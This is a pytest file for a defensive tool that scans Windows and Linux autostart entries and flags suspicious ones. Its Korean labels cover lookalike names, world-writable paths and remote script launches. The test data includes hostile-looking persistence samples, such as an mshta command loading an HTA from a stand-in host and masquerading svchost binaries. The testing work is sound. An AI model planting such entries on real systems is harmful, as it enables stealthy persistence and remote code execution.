import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_text
from lab.command_tool import look_command
from lab.startup_tool import LINUX, SAMPLES, WINDOWS, look_startup


def found(kind, command, user="mina"):
    quoted = command.replace('"', '""')
    return [(i.severity, i.title) for i in look_startup(f'"Kind","Name","Command","User"\n"{kind}","x","{quoted}","{user}"\n').issues]


@pytest.mark.parametrize("kind, command", [
    ("Service", r"C:\Windows\system32\svchost.exe -k netsvcs -p"), ("Service", r'"C:\Program Files\Docker\Docker\com.docker.service"'), ("Service", r"C:\Windows\System32\lsass.exe"),
    ("Service", r'"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1-0\MsMpEng.exe"'), ("Service", r"C:\Windows\servicing\TrustedInstaller.exe"),
    ("Startup", r"C:\Users\mina\AppData\Local\Discord\Update.exe --processStart Discord.exe"), ("Startup", r"%windir%\system32\SecurityHealthSystray.exe"),
    ("Startup", r'"C:\Users\mina\AppData\Local\Programs\Notion\Notion.exe"'), ("Task", r"%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe"),
    ("Task", r"%systemroot%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations"), ("Task", "BthUdTask.exe $(Arg0)"), ("Task", r"powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\backup.ps1"),
    ("Task", r"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -File C:\Windows\x.ps1"),
])
def test_ordinary_windows_items(kind, command):
    assert found(kind, command, "SYSTEM") == []


@pytest.mark.parametrize("kind, command, user, expected", [
    ("Startup", r"C:\Users\mina\AppData\Roaming\svchost.exe", "mina", ("높음", "윈도우 프로그램의 이름을 빌림")),
    ("Startup", r"C:\Program Files\x\svch0st.exe", "mina", ("높음", "윈도우 프로그램과 닮은 이름")),
    ("Startup", r"C:\Users\mina\AppData\Local\Temp\a\b.exe", "mina", ("중간", "낯선 폴더에서 실행함")),
    ("Task", r"C:\Users\Public\b.exe", "SYSTEM", ("높음", "아무나 쓸 수 있는 폴더에서 실행함")),
    ("Task", r'wscript.exe "C:\Users\mina\Documents\a\run.vbs"', "mina", ("중간", "내 폴더의 스크립트를 실행함")),
    ("Task", "mshta https://x.example/a.hta", "mina", ("높음", "윈도우에 든 프로그램을 빌려 실행함")),
    ("Service", r"C:\Program Files\Scan Tools\helper.exe -run", "LocalSystem", ("낮음", "빈칸이 든 경로에 따옴표가 없음")),
    ("WMI", r"C:\Tools\a.exe", "SYSTEM", ("중간", "눈에 띄지 않는 자동 실행")),
])
def test_finds_windows(kind, command, user, expected):
    assert expected in found(kind, command, user)


def test_linux():
    looked = look_startup(SAMPLES["linux"][1])
    assert [(i.kind, i.user, i.when) for i in looked.items] == [("cron", "", "0 3 * * *"), ("cron", "", "*/5 * * * *"), ("cron", "root", "17 *	* * *"), ("cron", "root", "@reboot"),
                                                              ("systemd", "root", ""), ("systemd", "shop", "")]
    assert [i.title for i in looked.issues] == ["인터넷에서 받아 바로 실행함", "아무나 쓸 수 있는 폴더에서 실행함"]
    late = look_startup("# /etc/systemd/system/a.service\n[Service]\nExecStart=/tmp/a\nUser=kim\n")
    assert late.items[0].user == "kim" and late.issues[0].severity == "중간"
    quiet = ("0 4 * * * python3 /home/kim/job.py", "@daily root /usr/sbin/logrotate /etc/logrotate.conf", "*/10 * * * * curl -fsS https://hc.example/ping > /dev/null", "0 0 * * sun cd /srv/app && ./cleanup.sh",
             "0 5 * * 1 tar czf /backup/a.tgz /home", "25 6 * * * root test -x /usr/sbin/anacron || run-parts /etc/cron.daily", "@reboot /home/kim/.nvm/versions/node/v22/bin/pm2 resurrect")
    for row in quiet:
        assert look_startup(row).issues == [], row
    assert look_startup("0 4 * * * python3 /home/kim/job.py").items[0].command.startswith("python3")
    assert look_startup("hello") is None


def test_our_own_commands_are_quiet():
    assert look_command(WINDOWS).issues == [] and look_command(LINUX).issues == []


def test_page(client):  # noqa: F811
    page = send(client, "/tools/startup", sample="windows").text
    assert "7개 가운데 확인할 것 2개" in page and "human-check.example" in page and "Disable-ScheduledTask" in page
    assert "찾지 못했습니다" in send(client, "/tools/startup", text="x").text and "/tools/startup" in client.get("/tools").text
    assert all(tool_for_text(text) == "startup_tool" for _n, text in SAMPLES.values())


def test_large_input_is_fast():
    began = time.perf_counter()
    for piece in ('"Task","a","C:\\Program Files\\a b\\c.exe -x","SYSTEM"\n', "* * * * * root /tmp/a\n", "* * * * * " + "* " * 200, "@reboot a ", '"', "ExecStart=/a b\n"):
        for head in ("", '"Kind","Name","Command","User"\n'):
            try:
                look_startup(head + piece * (500_000 // len(piece)))
            except ValueError as exc:
                assert "CSV" in str(exc)
    assert time.perf_counter() - began < 25
